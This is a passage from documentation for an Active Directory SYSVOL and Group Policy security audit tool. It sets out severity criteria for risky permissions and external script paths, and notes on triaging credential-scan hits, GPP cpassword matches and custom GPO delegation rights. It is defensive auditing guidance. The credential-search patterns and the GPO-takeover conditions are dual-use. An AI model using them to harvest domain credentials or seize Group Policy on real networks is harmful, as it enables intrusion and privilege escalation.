- Write/modify access on any SYSVOL folder by any risky principal.
- GPO edit rights assigned to a non-Tier-0 identity on any GPO not linked to the DC OU
  or domain root.
- External script path references resolving to a server outside the domain FQDN.
- Executable or installer file on an external path writable by Domain Computers or BUILTIN\Users.
- External path directory with write access granted to any risky principal.

### Medium

Conditions that should be addressed during normal maintenance:
- Write access on non-executable SYSVOL files (`.xml .ini .config .txt`).
- External script path resolving to a domain server but outside SYSVOL and NETLOGON (DFS
  namespace paths, member server shares).

### Info

Informational findings that require investigation but cannot be directly classified without
additional context:
- External path that cannot be reached from the scanning host. Investigate for DNS tombstoning
  risk. Presence at `Info` level does not mean the finding is safe.

---

## Operational Notes

### Credential Scan -- False Positives

`Search-SysvolScriptRisks` does not filter results. Patterns like `password` and `credential`
match comment lines, documentation strings, and variable names that do not contain real
credentials. Every match is exported so a human analyst can review `LineContent` and triage.

For each Critical finding, the key question is whether the matched value is a string literal
assigned to a variable, passed as a parameter, or embedded in a command -- versus a comment,
label, or variable name. A line containing `$password = "P@ssword1!"` is a credential. A line
containing `# Ensure the password meets policy` is not.

### GPP cpassword -- Zero False Positives

`Search-SysvolGppCpassword` searches only the six known GPP file types for the literal
`cpassword` attribute. This pattern has effectively zero false-positive rate. Any match is a
real finding and should be treated as an exposed credential from the moment it was written.

### GPO Delegation -- GpoCustom Findings

When `Search-GpoDelegation` reports `GpoCustom`, the `CustomRights` field shows the raw
ActiveDirectory rights from the GPO's security descriptor. Common benign scenarios:

- `ReadProperty, ListChildren` plus the "Apply Group Policy" extended right: this is a
  read-only delegation used for WMI filter evaluation or GPO targeting. Low risk.
- `WriteProperty` on all attributes, or `CreateChild, DeleteChild`: these are write-level
  permissions achieved through a back-channel ACL edit. Treat as equivalent to `GpoEdit`.
- `ExtendedRight` on an unrecognised GUID: look up the GUID in Active Directory schema to
  determine what extended right it represents before assessing risk.

If `CustomRights` cannot be resolved (the field shows a diagnostic message), manually inspect
the GPO's ACL using `Get-Acl "AD:\CN={GUID},CN=Policies,CN=System,DC=domain,DC=com"`.

### External Script Paths -- Drive Maps Are Excluded

UNC paths appearing in GPO drive-mapping preference settings are filtered from the external
paths report. These paths mount shares for users and do not execute scripts. Filtering them
reduces noise without affecting the security coverage of the audit.

### External Script Paths -- Correlation Fields

The `SourceGPOName`, `SourceGPOGuid`, and `GPOSetting` fields in the permission findings
report answer the question "why was this path flagged?" For every path with a risky ACL, the
report shows which specific GPO references it and in what capacity (e.g., "PowerShell Script
Reference"). Use the `GPOGuid` to open the exact GPO in GPMC without searching.
